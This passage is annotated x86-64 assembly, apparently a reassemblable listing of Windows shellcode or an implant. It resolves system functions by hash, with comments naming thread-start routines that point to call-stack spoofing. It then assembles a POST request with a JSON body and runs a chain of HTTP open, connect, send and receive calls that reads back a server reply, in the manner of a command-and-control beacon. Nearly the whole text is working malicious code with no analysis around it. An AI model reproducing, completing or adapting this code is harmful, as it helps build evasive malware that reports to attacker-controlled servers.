.L13e5:
    mov qword ptr [rbp + 0x20], r8
.L13e9:
    cmp ecx, 9
.L13ec:
    jg short .L1421
.L13ee:
    mov edx, 9
.L13f3:
    movsxd r8, ecx
.L13f6:
    mov rax, qword ptr [rbp + 0x18]
.L13fa:
    mov rdi, qword ptr [rbp + 0x18]
.L13fe:
    sub edx, ecx
.L1400:
    add rdx, r8
.L1403:
    lea rax, [rax + r8*8]
.L1407:
    lea rdx, [rdi + rdx*8 + 8]
.L140c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L1410:
    mov qword ptr [rax + 0x10], 0
.L1418:
    add rax, 8
.L141c:
    cmp rdx, rax
.L141f:
    jne short .L1410
.L1421:
    mov rax, qword ptr [rbp + 0x20]
.L1425:
    cmp qword ptr [rbx + 0x168], 0
.L142d:
    mov dword ptr [rax], 0
.L1433:
    je .L17e8
.L1439:
    cmp qword ptr [rbx + 0x170], 0
.L1441:
    je .L1820
.L1447:
    cmp qword ptr [rbx + 0x1b0], 0
.L144f:
    lea r12, [rbx + 0x1c8]
.L1456:
    je .L1738
.L145c:
    mov rdx, qword ptr [rbx + 0x168]
.L1463:
    mov esi, 8
.L1468:
    test rdx, rdx
.L146b:
    je short .L147b
.L146d:
    mov rcx, rbx
.L1470:
    call .Lb70
.L1475:
    mov esi, eax
.L1477:
    add rsi, 8
.L147b:
    mov rdx, qword ptr [rbx + 0x170]
.L1482:
    mov edi, 8
.L1487:
    test rdx, rdx
.L148a:
    je short .L149a
.L148c:
    mov rcx, rbx
.L148f:
    call .Lb70
.L1494:
    mov edi, eax
.L1496:
    add rdi, 8
.L149a:
    mov rdx, qword ptr [rbx + 0x1c8]
.L14a1:
    mov r15d, 8
.L14a7:
    test rdx, rdx
.L14aa:
    je short .L14ba
.L14ac:
    mov rcx, rbx
.L14af:
    call .Lb70
.L14b4:
    mov ecx, eax
.L14b6:
    lea r15, [rcx + 8]
.L14ba:
    add rsi, rdi
.L14bd:
    xor ecx, ecx
.L14bf:
    lea r14, [rsp + 0x48]
.L14c4:
    lea rax, [rsi + r15]
.L14c8:
    lea rsi, [rsp + 0x58]
.L14cd:
    mov edx, eax
.L14cf:
    mov qword ptr [rsp + 0x30], rax
.L14d4:
    call .L12b0
.L14d9:
    mov r8d, 8
.L14df:
    mov rdx, r12
.L14e2:
    mov r13, rax
.L14e5:
    mov rcx, rax
.L14e8:
    call .L35a0
.L14ed:
    lea rcx, [r13 + r15]
.L14f2:
    lea rdx, [rbx + 0x170]
.L14f9:
    mov r8d, 8
.L14ff:
    call .L35a0
.L1504:
    lea rcx, [rdi + r15]
.L1508:
    lea r15, [rsp + 0x60]
.L150d:
    mov r8d, 8
.L1513:
    lea rdx, [rbx + 0x168]
.L151a:
    add rcx, r13
.L151d:
    call .L35a0
.L1522:
    mov eax, 0xffffff02
.L1527:
    mov edx, 0xffffff02
.L152c:
    mov ecx, 0xffffff02
.L1531:
    mov word ptr [rsp + 0x48], ax
.L1536:
    lea rax, [rsp + 0x4b]
.L153b:
    mov r8d, 0xffffff02
.L1541:
    mov r9, rsi
.L1544:
    mov qword ptr [rsp + 0x88], rax
.L154c:
    lea rax, [rsp + 0x4e]
.L1551:
    mov rdi, qword ptr [rbx + 0xe8]
.L1558:
    mov qword ptr [rsp + 0x90], rax
.L1560:
    lea rax, [rsp + 0x51]
.L1565:
    mov qword ptr [rsp + 0x98], rax
.L156d:
    lea rax, [rsp + 0x54]
.L1572:
    mov qword ptr [rsp + 0xa0], rax
.L157a:
    mov rax, qword ptr [rbx + 0xe0]
.L1581:
    mov byte ptr [rsp + 0x4a], 0xe3
.L1586:
    mov qword ptr [rsp + 0x68], rax
.L158b:
    mov rax, qword ptr [rbx + 0xd8]
.L1592:
    mov word ptr [rsp + 0x4b], dx
.L1597:
    mov qword ptr [rsp + 0x70], rax
.L159c:
    lea rax, [rsp + 0x78]
.L15a1:
    mov byte ptr [rsp + 0x4d], 0xe5
.L15a6:
    mov word ptr [rsp + 0x4e], cx
.L15ab:
    mov byte ptr [rsp + 0x50], 0xe7
.L15b0:
    mov byte ptr [rsp + 0x53], 0xe6
.L15b5:
    mov dword ptr [rsp + 0x54], 0xe4ff4103
.L15bd:
    mov qword ptr [rsp + 0x58], 0
.L15c6:
    mov qword ptr [rsp + 0x38], rax
.L15cb:
    mov word ptr [rsp + 0x51], r8w
.L15d1:
    mov r8d, 2
.L15d7:
    xor esi, esi
.L15d9:
    mov rax, r14
.L15dc:
    lea rdx, [rax + 1]
.L15e0:
    mov rcx, rdi
.L15e3:
    movsxd r12, esi
.L15e6:
    call .L740
.L15eb:
    mov rdx, qword ptr [rsp + 0x58]
.L15f0:
    test rdx, rdx
.L15f3:
    jne short .L1670
.L15f5:
    add rsi, 1
.L15f9:
    cmp rsi, 5
.L15fd:
    je short .L1610
.L15ff:
    mov rax, qword ptr [rsp + rsi*8 + 0x80]
.L1607:
    movzx r8d, byte ptr [rax]
.L160b:
    jmp short .L15dc
.L160d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L1610:
    add r15, 8
.L1614:
    cmp qword ptr [rsp + 0x38], r15
.L1619:
    je short .L1630
.L161b:
    mov rdi, qword ptr [r15]
.L161e:
    movzx r8d, byte ptr [rsp + 0x48]
.L1624:
    jmp short .L15d7
.L1626:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L1630:
    xor r12d, r12d
.L1633:
    test r13, r13
.L1636:
    je short .L1654
.L1638:
    mov rax, qword ptr gs:[0x30]
.L1641:
    mov rax, qword ptr [rax + 0x60]
.L1645:
    mov r8, r13
.L1648:
    xor edx, edx
.L164a:
    mov rcx, qword ptr [rax + 0x30]
.L164e:
    call qword ptr [rbx + 0x120]
.L1654:
    lea rsp, [rbp - 0x38]
.L1658:
    mov rax, r12
.L165b:
    pop rbx
.L165c:
    pop rsi
.L165d:
    pop rdi
.L165e:
    pop r12
.L1660:
    pop r13
.L1662:
    pop r14
.L1664:
    pop r15
.L1666:
    pop rbp
.L1667:
    ret
.L1668:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1670:
    mov rax, qword ptr [rbp + 0x20]
.L1674:
    mov rcx, rbx
.L1677:
    mov rsi, r9
.L167a:
    mov dword ptr [rax], 1
.L1680:
    call .Lb70
.L1685:
    mov r14, qword ptr [rsp + 0x30]
.L168a:
    xor ecx, ecx
.L168c:
    mov qword ptr [rsp + 0xc0], r12
.L1694:
    mov edi, eax
.L1696:
    mov qword ptr [rsp + 0xb8], r12
.L169e:
    lea rdx, [r14 + rdi + 8]
.L16a3:
    mov qword ptr [rsp + 0xb0], 0
.L16af:
    mov qword ptr [rsp + 0xd0], rdx
.L16b7:
    mov qword ptr [rsp + 0xc8], 0
.L16c3:
    call .L12b0
.L16c8:
    mov rdx, rsi
.L16cb:
    mov r8d, 8
.L16d1:
    mov rcx, rax
.L16d4:
    mov qword ptr [rsp + 0xc8], rax
.L16dc:
    call .L35a0
.L16e1:
    mov rax, qword ptr [rsp + 0xc8]
.L16e9:
    mov r8, r14
.L16ec:
    mov rdx, r13
.L16ef:
    lea rcx, [rdi + rax + 8]
.L16f4:
    call .L35a0
.L16f9:
    mov rcx, qword ptr [rbp + 0x18]
.L16fd:
    lea rdx, [rsp + 0xb0]
.L1705:
    call .L138
.L170a:
    mov r8, qword ptr [rsp + 0xc8]
.L1712:
    xor edx, edx
.L1714:
    mov r12, rax
.L1717:
    mov rax, qword ptr gs:[0x30]
.L1720:
    mov rax, qword ptr [rax + 0x60]
.L1724:
    mov rcx, qword ptr [rax + 0x30]
.L1728:
    call qword ptr [rbx + 0x120]
.L172e:
    jmp .L1633
.L1733:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1738:
    mov r8, qword ptr [rbx + 0xd8]
.L173f:
    mov edx, 0xbc61eedd   /* API hash 0xbc61eedd -> NtQueryInformationThread */
.L1744:
    mov rcx, rbx
.L1747:
    call .L610
.L174c:
    xor edx, edx
.L174e:
    mov r8d, 1
.L1754:
    mov qword ptr [rbx + 0x1b0], rax
.L175b:
    mov rcx, rax
.L175e:
    call .Ldd0
.L1763:
    mov rcx, qword ptr [rbx + 0x1b0]
.L176a:
    mov word ptr [rbx + 0x1b8], ax
.L1771:
    call .Laf0
.L1776:
    mov dword ptr [rsp + 0x20], 8
.L177e:
    mov r9, r12
.L1781:
    mov r8d, 9
.L1787:
    mov qword ptr [rbx + 0x1c0], rax
.L178e:
    mov rdx, 0xfffffffffffffffe
.L1795:
    mov rcx, rbx
.L1798:
    mov qword ptr [rsp + 0x28], 0
.L17a1:
    call .L3cd0
.L17a6:
    test eax, eax
.L17a8:
    jne .L145c
.L17ae:
    mov rcx, qword ptr [rbx + 0x1c8]
.L17b5:
    test rcx, rcx
.L17b8:
    je .L145c
.L17be:
    movabs rax, 0x7fefffffffff
.L17c8:
    cmp rcx, rax
.L17cb:
    .byte 0x0f,0x8e,0x7e,0x00,0x00,0x00   /* jle 0x184f */
.L17d1:
    call .La70
.L17d6:
    mov qword ptr [rbx + 0x1c8], rax
.L17dd:
    jmp .L145c
.L17e2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L17e8:
    mov r8, qword ptr [rbx + 0xd8]
.L17ef:
    mov edx, 0x4403dbad   /* API hash 0x4403dbad -> RtlUserThreadStart */
.L17f4:
    mov rcx, rbx
.L17f7:
    call .L610
.L17fc:
    mov qword ptr [rbx + 0x168], rax
.L1803:
    mov rcx, rax
.L1806:
    call .La70
.L180b:
    cmp qword ptr [rbx + 0x170], 0
.L1813:
    mov qword ptr [rbx + 0x168], rax
.L181a:
    jne .L1447
.L1820:
    mov r8, qword ptr [rbx + 0xe0]
.L1827:
    mov edx, 0x97ad5c6a   /* API hash 0x97ad5c6a -> BaseThreadInitThunk */
.L182c:
    mov rcx, rbx
.L182f:
    call .L610
.L1834:
    mov qword ptr [rbx + 0x170], rax
.L183b:
    mov rcx, rax
.L183e:
    call .La70
.L1843:
    mov qword ptr [rbx + 0x170], rax
.L184a:
    jmp .L1447
.L184f:
    mov r8, qword ptr [rbx + 0xd8]
.L1856:
    mov rcx, rbx
.L1859:
    mov edx, 0x7d7f8ad8   /* API hash 0x7d7f8ad8 -> RtlInitializeResource */
.L185e:
    call .L610
.L1863:
    mov qword ptr [rbx + 0x1c8], rax
.L186a:
    mov rcx, rax
.L186d:
    jmp .L17d1
.L1872:
    nop
.L1873:
    nop
.L1874:
    nop
.L1875:
    nop
.L1876:
    nop
.L1877:
    nop
.L1878:
    nop
.L1879:
    nop
.L187a:
    nop
.L187b:
    nop
.L187c:
    nop
.L187d:
    nop
.L187e:
    nop
.L187f:
    nop
.L1880:
    push rbp
.L1881:
    mov r9d, 0x7d22
.L1887:
    movabs rax, 0x222c313a2233227b   /* literal "{"3":1,"" */
.L1891:
    mov rbp, rsp
.L1894:
    push r15
.L1896:
    push r14
.L1898:
    mov r14, rcx
.L189b:
    push r13
.L189d:
    push r12
.L189f:
    push rdi
.L18a0:
    push rsi
.L18a1:
    push rbx
.L18a2:
    and rsp, 0xfffffffffffffff0
.L18a6:
    sub rsp, 0x110
.L18ad:
    lea r13, [rsp + 0xa3]
.L18b5:
    mov word ptr [rsp + 0x71], r9w
.L18bb:
    lea r12, [rsp + 0x71]
.L18c0:
    mov rcx, r13
.L18c3:
    mov byte ptr [rsp + 0x87], 0
.L18cb:
    mov dword ptr [rsp + 0x83], 0x54534f50   /* literal "POST" */
.L18d6:
    mov qword ptr [rsp + 0xa3], rax
.L18de:
    mov dword ptr [rsp + 0xab], 0x223a2230   /* literal "0":"" */
.L18e9:
    mov byte ptr [rsp + 0xaf], 0
.L18f1:
    mov byte ptr [rsp + 0x73], 0
.L18f6:
    mov dword ptr [rsp + 0x74], 0
.L18fe:
    mov qword ptr [rsp + 0x88], 0
.L190a:
    mov qword ptr [rsp + 0x90], 0
.L1916:
    mov dword ptr [rsp + 0x78], 0x1100
.L191e:
    call .L3680
.L1923:
    mov rcx, qword ptr [r14 + 0xb0]
.L192a:
    mov rbx, rax
.L192d:
    call .L3680
.L1932:
    mov rcx, r12
.L1935:
    add ebx, eax
.L1937:
    call .L3680
.L193c:
    mov edx, 8
.L1941:
    add ebx, eax
.L1943:
    mov rax, qword ptr gs:[0x30]
.L194c:
    mov rax, qword ptr [rax + 0x60]
.L1950:
    lea esi, [rbx + 1]
.L1953:
    mov r8, rsi
.L1956:
    mov rcx, qword ptr [rax + 0x30]
.L195a:
    call qword ptr [r14 + 0x110]
.L1961:
    mov rdx, r13
.L1964:
    mov rcx, rax
.L1967:
    mov r15, rax
.L196a:
    call .L35e0
.L196f:
    mov rdx, qword ptr [r14 + 0xb0]
.L1976:
    mov rcx, r15
.L1979:
    call .L35e0
.L197e:
    mov rdx, r12
.L1981:
    mov rcx, r15
.L1984:
    call .L35e0
.L1989:
    mov r8, rsi
.L198c:
    mov edx, 8
.L1991:
    mov rax, qword ptr gs:[0x30]
.L199a:
    mov rax, qword ptr [rax + 0x60]
.L199e:
    mov rcx, qword ptr [rax + 0x30]
.L19a2:
    call qword ptr [r14 + 0x110]
.L19a9:
    mov r8d, ebx
.L19ac:
    mov rcx, r15
.L19af:
    mov dword ptr [rsp + 0x20], 8
.L19b7:
    mov r9, qword ptr [r14 + 0xc0]
.L19be:
    mov rdx, rax
.L19c1:
    mov qword ptr [rsp + 0x58], rax
.L19c6:
    call .L1b0
.L19cb:
    mov eax, dword ptr [r14 + 0xac]
.L19d2:
    test eax, eax
.L19d4:
    je .L2330
.L19da:
    cmp eax, 1
.L19dd:
    je .L2418
.L19e3:
    cmp eax, 2
.L19e6:
    je .L2380
.L19ec:
    mov rcx, qword ptr [rsp + 0x90]
.L19f4:
    lea rsi, [rsp + 0xb0]
.L19fc:
    call .L3680
.L1a01:
    mov rcx, qword ptr [r14 + 0x78]
.L1a05:
    mov rbx, rax
.L1a08:
    call .L3680
.L1a0d:
    mov rcx, qword ptr [r14 + 0x80]
.L1a14:
    add ebx, eax
.L1a16:
    call .L3680
.L1a1b:
    mov rdx, qword ptr gs:[0x30]
.L1a24:
    mov rdx, qword ptr [rdx + 0x60]
.L1a28:
    lea r8d, [rbx + rax + 1]
.L1a2d:
    mov rcx, qword ptr [rdx + 0x30]
.L1a31:
    mov edx, 8
.L1a36:
    call qword ptr [r14 + 0x110]
.L1a3d:
    mov rdx, qword ptr [r14 + 0x78]
.L1a41:
    mov rcx, rax
.L1a44:
    mov rdi, rax
.L1a47:
    mov qword ptr [rsp + 0x50], rax
.L1a4c:
    call .L35e0
.L1a51:
    mov rdx, qword ptr [rsp + 0x90]
.L1a59:
    mov rcx, rdi
.L1a5c:
    call .L35e0
.L1a61:
    mov rdx, qword ptr [r14 + 0x80]
.L1a68:
    mov rcx, rdi
.L1a6b:
    lea rdi, [rsp + 0x74]
.L1a70:
    call .L35e0
.L1a75:
    mov rdx, qword ptr [r14 + 0x60]
.L1a79:
    mov rcx, qword ptr [r14 + 0x1d0]
.L1a80:
    mov r8, rdi
.L1a83:
    mov qword ptr [rsp + 0xb8], 5
.L1a8f:
    cmp rdx, 1
.L1a93:
    mov qword ptr [rsp + 0xb0], rcx
.L1a9b:
    mov rcx, qword ptr [r14 + 0xb8]
.L1aa2:
    sbb rax, rax
.L1aa5:
    mov qword ptr [rsp + 0xd0], rdx
.L1aad:
    not rax
.L1ab0:
    mov qword ptr [rsp + 0xc0], rcx
.L1ab8:
    mov rcx, r14
.L1abb:
    mov qword ptr [rsp + 0xd8], 0
.L1ac7:
    and eax, 3
.L1aca:
    cmp rdx, 1
.L1ace:
    mov rdx, rsi
.L1ad1:
    sbb r12d, r12d
.L1ad4:
    mov qword ptr [rsp + 0xc8], rax
.L1adc:
    mov qword ptr [rsp + 0xe0], 0
.L1ae8:
    not r12d
.L1aeb:
    and r12d, 3
.L1aef:
    cmp dword ptr [r14 + 0xa8], 1
.L1af7:
    sbb ebx, ebx
.L1af9:
    call .L13c0
.L1afe:
    mov r8d, dword ptr [rsp + 0x74]
.L1b03:
    and ebx, 0xff800000
.L1b09:
    sub ebx, 0x7b37fd00
.L1b0f:
    test r8d, r8d
.L1b12:
    jne short .L1b34
.L1b14:
    mov dword ptr [rsp + 0x20], 0
.L1b1c:
    mov rcx, qword ptr [r14 + 0xb8]
.L1b23:
    xor r9d, r9d
.L1b26:
    mov edx, r12d
.L1b29:
    mov r8, qword ptr [r14 + 0x60]
.L1b2d:
    call qword ptr [r14 + 0x1d0]
.L1b34:
    mov qword ptr [rsp + 0x68], rax
.L1b39:
    mov rdx, qword ptr [rsp + 0x68]
.L1b3e:
    test rdx, rdx
.L1b41:
    je .L2299
.L1b47:
    mov rax, qword ptr [r14 + 0x1d8]
.L1b4e:
    mov qword ptr [rsp + 0xc0], rdx
.L1b56:
    mov rcx, r14
.L1b59:
    mov r8, rdi
.L1b5c:
    mov qword ptr [rsp + 0xb8], 8
.L1b68:
    mov rdx, rsi
.L1b6b:
    mov qword ptr [rsp + 0xb0], rax
.L1b73:
    mov rax, qword ptr [r14]
.L1b76:
    mov qword ptr [rsp + 0xd8], 0
.L1b82:
    mov qword ptr [rsp + 0xc8], rax
.L1b8a:
    mov eax, dword ptr [r14 + 0xa4]
.L1b91:
    mov qword ptr [rsp + 0xe0], 0
.L1b9d:
    mov qword ptr [rsp + 0xd0], rax
.L1ba5:
    mov qword ptr [rsp + 0xe8], 3
.L1bb1:
    mov qword ptr [rsp + 0xf0], 0
.L1bbd:
    mov qword ptr [rsp + 0xf8], 0
.L1bc9:
    call .L13c0
.L1bce:
    mov ecx, dword ptr [rsp + 0x74]
.L1bd2:
    test ecx, ecx
.L1bd4:
    jne short .L1c12
.L1bd6:
    mov qword ptr [rsp + 0x38], 0
.L1bdf:
    mov rdx, qword ptr [r14]
.L1be2:
    xor r9d, r9d
.L1be5:
    mov dword ptr [rsp + 0x30], 0
.L1bed:
    movzx r8d, word ptr [r14 + 0xa4]
.L1bf5:
    mov dword ptr [rsp + 0x28], 3
.L1bfd:
    mov rcx, qword ptr [rsp + 0x68]
.L1c02:
    mov qword ptr [rsp + 0x20], 0
.L1c0b:
    call qword ptr [r14 + 0x1d8]
.L1c12:
    mov qword ptr [rsp + 0x48], rax
.L1c17:
    mov rdx, qword ptr [rsp + 0x48]
.L1c1c:
    test rdx, rdx
.L1c1f:
    je .L228d
.L1c25:
    mov rax, qword ptr [r14 + 0x1e0]
.L1c2c:
    mov qword ptr [rsp + 0xc0], rdx
.L1c34:
    mov r8, rdi
.L1c37:
    mov rdx, rsi
.L1c3a:
    lea r13, [rsp + 0x83]
.L1c42:
    mov rcx, r14
.L1c45:
    mov qword ptr [rsp + 0xb8], 8
.L1c51:
    mov qword ptr [rsp + 0xb0], rax
.L1c59:
    mov rax, qword ptr [r14 + 8]
.L1c5d:
    mov qword ptr [rsp + 0xc8], r13
.L1c65:
    mov qword ptr [rsp + 0xd0], rax
.L1c6d:
    mov eax, ebx
.L1c6f:
    mov qword ptr [rsp + 0xd8], 0
.L1c7b:
    mov qword ptr [rsp + 0xe0], 0
.L1c87:
    mov qword ptr [rsp + 0xe8], 0
.L1c93:
    mov qword ptr [rsp + 0xf0], rax
.L1c9b:
    mov qword ptr [rsp + 0xf8], 0
.L1ca7:
    call .L13c0
.L1cac:
    mov edx, dword ptr [rsp + 0x74]
.L1cb0:
    test edx, edx
.L1cb2:
    jne short .L1ce9
.L1cb4:
    mov dword ptr [rsp + 0x30], ebx
.L1cb8:
    mov r8, qword ptr [r14 + 8]
.L1cbc:
    xor r9d, r9d
.L1cbf:
    mov rdx, r13
.L1cc2:
    mov qword ptr [rsp + 0x38], 0
.L1ccb:
    mov rcx, qword ptr [rsp + 0x48]
.L1cd0:
    mov qword ptr [rsp + 0x28], 0
.L1cd9:
    mov qword ptr [rsp + 0x20], 0
.L1ce2:
    call qword ptr [r14 + 0x1e0]
.L1ce9:
    mov r12, rax
.L1cec:
    test rax, rax
.L1cef:
    je .L2281
.L1cf5:
    mov rcx, qword ptr [r14 + 0x68]
.L1cf9:
    mov rax, qword ptr [r14 + 0x1e8]
.L1d00:
    test rcx, rcx
.L1d03:
    je .L1dde
.L1d09:
    cmp qword ptr [r14 + 0x70], 0
.L1d0e:
    je .L1dde
.L1d14:
    mov qword ptr [rsp + 0xd0], rcx
.L1d1c:
    mov qword ptr [rsp + 0xb0], rax
.L1d24:
    mov qword ptr [rsp + 0xb8], 4
.L1d30:
    mov qword ptr [rsp + 0xc0], r12
.L1d38:
    mov qword ptr [rsp + 0xc8], 0x2b
.L1d44:
    call .L3680
.L1d49:
    mov r8, rdi
.L1d4c:
    mov rdx, rsi
.L1d4f:
    mov rcx, r14
.L1d52:
    add rax, 1
.L1d56:
    mov qword ptr [rsp + 0xd8], rax
.L1d5e:
    call .L13c0
.L1d63:
    mov r13d, dword ptr [rsp + 0x74]
.L1d68:
    test r13d, r13d
.L1d6b:
    je .L2530
.L1d71:
    mov rcx, qword ptr [r14 + 0x70]
.L1d75:
    mov rax, qword ptr [r14 + 0x1e8]
.L1d7c:
    mov qword ptr [rsp + 0xb8], 4
.L1d88:
    mov qword ptr [rsp + 0xc0], r12
.L1d90:
    mov qword ptr [rsp + 0xd0], rcx
.L1d98:
    mov qword ptr [rsp + 0xb0], rax
.L1da0:
    mov qword ptr [rsp + 0xc8], 0x2c
.L1dac:
    call .L3680
.L1db1:
    mov r8, rdi
.L1db4:
    mov rdx, rsi
.L1db7:
    mov rcx, r14
.L1dba:
    add rax, 1
.L1dbe:
    mov qword ptr [rsp + 0xd8], rax
.L1dc6:
    call .L13c0
.L1dcb:
    mov ebx, dword ptr [rsp + 0x74]
.L1dcf:
    test ebx, ebx
.L1dd1:
    je .L2500
.L1dd7:
    mov rax, qword ptr [r14 + 0x1e8]
.L1dde:
    lea rbx, [rsp + 0x78]
.L1de3:
    mov r8, rdi
.L1de6:
    mov rdx, rsi
.L1de9:
    mov rcx, r14
.L1dec:
    mov qword ptr [rsp + 0xb0], rax
.L1df4:
    mov qword ptr [rsp + 0xb8], 4
.L1e00:
    mov qword ptr [rsp + 0xc0], r12
.L1e08:
    mov qword ptr [rsp + 0xc8], 0x1f
.L1e14:
    mov qword ptr [rsp + 0xd0], rbx
.L1e1c:
    mov qword ptr [rsp + 0xd8], 4
.L1e28:
    call .L13c0
.L1e2d:
    mov r11d, dword ptr [rsp + 0x74]
.L1e32:
    test r11d, r11d
.L1e35:
    je .L2360
.L1e3b:
    mov r10d, dword ptr [r14 + 0xa0]
.L1e42:
    xor ebx, ebx
.L1e44:
    test r10d, r10d
.L1e47:
    jle .L1edc
.L1e4d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L1e50:
    mov rax, qword ptr [r14 + 0x1f0]
.L1e57:
    mov r8, rdi
.L1e5a:
    mov rdx, rsi
.L1e5d:
    mov rcx, r14
.L1e60:
    mov qword ptr [rsp + 0xb8], 4
.L1e6c:
    mov qword ptr [rsp + 0xb0], rax
.L1e74:
    mov rax, qword ptr [r14 + rbx*8 + 0x10]
.L1e79:
    mov qword ptr [rsp + 0xc0], r12
.L1e81:
    mov qword ptr [rsp + 0xc8], rax
.L1e89:
    mov qword ptr [rsp + 0xd0], 0xffffffffffffffff
.L1e95:
    mov qword ptr [rsp + 0xd8], 0x20000000
.L1ea1:
    call .L13c0
.L1ea6:
    mov r8d, dword ptr [rsp + 0x74]
.L1eab:
    test r8d, r8d
.L1eae:
    jne short .L1ecb
.L1eb0:
    mov rdx, qword ptr [r14 + rbx*8 + 0x10]
.L1eb5:
    mov r9d, 0x20000000
.L1ebb:
    mov r8d, 0xffffffff
.L1ec1:
    mov rcx, r12
.L1ec4:
    call qword ptr [r14 + 0x1f0]
.L1ecb:
    add rbx, 1
.L1ecf:
    cmp dword ptr [r14 + 0xa0], ebx
.L1ed6:
    jg .L1e50
.L1edc:
    mov rax, qword ptr [r14 + 0x1f8]
.L1ee3:
    mov qword ptr [rsp + 0xb8], 5
.L1eef:
    mov qword ptr [rsp + 0xc0], r12
.L1ef7:
    mov qword ptr [rsp + 0xb0], rax
.L1eff:
    mov rax, qword ptr [rsp + 0x50]
.L1f04:
    mov qword ptr [rsp + 0xc8], 0
.L1f10:
    mov rcx, rax
.L1f13:
    mov qword ptr [rsp + 0xd8], rax
.L1f1b:
    mov qword ptr [rsp + 0xd0], 0
.L1f27:
    call .L3680
.L1f2c:
    mov r8, rdi
.L1f2f:
    mov rdx, rsi
.L1f32:
    mov rcx, r14
.L1f35:
    mov qword ptr [rsp + 0xe0], rax
.L1f3d:
    call .L13c0
.L1f42:
    mov r9d, dword ptr [rsp + 0x74]
.L1f47:
    test r9d, r9d
.L1f4a:
    je .L2448
.L1f50:
    test eax, eax
.L1f52:
    je .L2277
.L1f58:
    lea rax, [rsp + 0x7c]
.L1f5d:
    lea rbx, [rsp + 0x98]
.L1f65:
    mov qword ptr [rsp + 0x40], r15
.L1f6a:
    xor r13d, r13d
.L1f6d:
    mov qword ptr [rsp + 0x60], rbx
.L1f72:
    mov r15, rax
.L1f75:
    jmp short .L1fe2
.L1f77:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1f80:
    lea r9d, [rax + 1]
.L1f84:
    mov edx, 8
.L1f89:
    call qword ptr [r14 + 0x118]
.L1f90:
    mov qword ptr [rsp + 0x88], rax
.L1f98:
    mov r8d, dword ptr [rsp + 0x98]
.L1fa0:
    mov ecx, r13d
.L1fa3:
    mov rdx, rbx
.L1fa6:
    add rcx, rax
.L1fa9:
    call .L35a0
.L1fae:
    xor edx, edx
.L1fb0:
    mov r8, rbx
.L1fb3:
    mov rax, qword ptr gs:[0x30]
.L1fbc:
    mov rax, qword ptr [rax + 0x60]
.L1fc0:
    mov rcx, qword ptr [rax + 0x30]
.L1fc4:
    call qword ptr [r14 + 0x120]
.L1fcb:
    add r13d, dword ptr [rsp + 0x98]
.L1fd3:
    mov rdx, qword ptr [rsp + 0x88]
.L1fdb:
    mov eax, r13d
.L1fde:
    mov byte ptr [rdx + rax], 0
.L1fe2:
    mov rax, qword ptr [r14 + 0x200]
.L1fe9:
    mov rcx, r14
.L1fec:
    mov r8, rdi
.L1fef:
    mov rdx, rsi
.L1ff2:
    mov dword ptr [rsp + 0x7c], 0
.L1ffa:
    mov qword ptr [rsp + 0xb0], rax
.L2002:
    mov qword ptr [rsp + 0xb8], 4
.L200e:
    mov qword ptr [rsp + 0xc0], r12
.L2016:
    mov qword ptr [rsp + 0xc8], r15
.L201e:
    mov qword ptr [rsp + 0xd0], 0
.L202a:
    mov qword ptr [rsp + 0xd8], 0
.L2036:
    call .L13c0
.L203b:
    mov ecx, dword ptr [rsp + 0x74]
.L203f:
    test ecx, ecx
.L2041:
    jne short .L2056
.L2043:
    xor r9d, r9d
.L2046:
    xor r8d, r8d
.L2049:
    mov rdx, r15
.L204c:
    mov rcx, r12
.L204f:
    call qword ptr [r14 + 0x200]
.L2056:
    test eax, eax
.L2058:
    je .L2160
.L205e:
    mov eax, dword ptr [rsp + 0x7c]
.L2062:
    test eax, eax
.L2064:
    je .L2160
.L206a:
    mov rdx, qword ptr gs:[0x30]
.L2073:
    mov rdx, qword ptr [rdx + 0x60]
.L2077:
    lea r8d, [rax + 1]
.L207b:
    mov rcx, qword ptr [rdx + 0x30]
.L207f:
    mov edx, 8
.L2084:
    call qword ptr [r14 + 0x110]
.L208b:
    mov rdx, rsi
.L208e:
    mov r8, rdi
.L2091:
    mov rcx, r14
.L2094:
    mov rbx, rax
.L2097:
    mov rax, qword ptr [r14 + 0x208]
.L209e:
    mov qword ptr [rsp + 0xb8], 4
.L20aa:
    mov qword ptr [rsp + 0xc0], r12
.L20b2:
    mov qword ptr [rsp + 0xb0], rax
.L20ba:
    mov eax, dword ptr [rsp + 0x7c]
.L20be:
    mov qword ptr [rsp + 0xc8], rbx
.L20c6:
    mov qword ptr [rsp + 0xd0], rax
.L20ce:
    mov rax, qword ptr [rsp + 0x60]
.L20d3:
    mov qword ptr [rsp + 0xd8], rax
.L20db:
    call .L13c0
.L20e0:
    mov edx, dword ptr [rsp + 0x74]
.L20e4:
    test edx, edx
.L20e6:
    jne short .L20ff
.L20e8:
    mov r9, qword ptr [rsp + 0x60]
.L20ed:
    mov r8d, dword ptr [rsp + 0x7c]
.L20f2:
    mov rdx, rbx
.L20f5:
    mov rcx, r12
.L20f8:
    call qword ptr [r14 + 0x208]
.L20ff:
    test eax, eax
.L2101:
    je .L2478
.L2107:
    mov eax, dword ptr [rsp + 0x98]
.L210e:
    test eax, eax
.L2110:
    je .L2478
.L2116:
    mov rdx, qword ptr gs:[0x30]
.L211f:
    mov r8, qword ptr [rsp + 0x88]
.L2127:
    mov rdx, qword ptr [rdx + 0x60]
.L212b:
    add eax, r13d
.L212e:
    mov rcx, qword ptr [rdx + 0x30]
.L2132:
    test r8, r8
.L2135:
    jne .L1f80
.L213b:
    lea r8d, [rax + 2]
.L213f:
    mov edx, 8
.L2144:
    call qword ptr [r14 + 0x110]
.L214b:
    mov qword ptr [rsp + 0x88], rax
.L2153:
    jmp .L1f98
.L2158:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2160:
    mov r15, qword ptr [rsp + 0x40]
.L2165:
    mov rcx, qword ptr [r14 + 0x88]
.L216c:
    mov r9, qword ptr [r14 + 0x90]
.L2173:
    mov rdx, qword ptr [rsp + 0x88]
.L217b:
    test rcx, rcx
